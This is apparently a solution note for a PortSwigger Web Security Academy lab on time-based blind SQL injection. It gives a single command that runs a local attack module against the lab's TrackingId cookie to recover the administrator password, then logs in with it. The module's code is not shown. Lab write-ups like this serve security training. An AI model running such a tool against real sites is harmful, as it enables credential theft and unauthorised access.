# Blind SQL injection with time delays and information retrieval

https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval

## Exploit

1. python -m lib.sqli.blind_time <lab-url> --path / --cookie TrackingId --delay 5 --threshold 2.5
2. Log in as administrator with the recovered password to solve the lab.
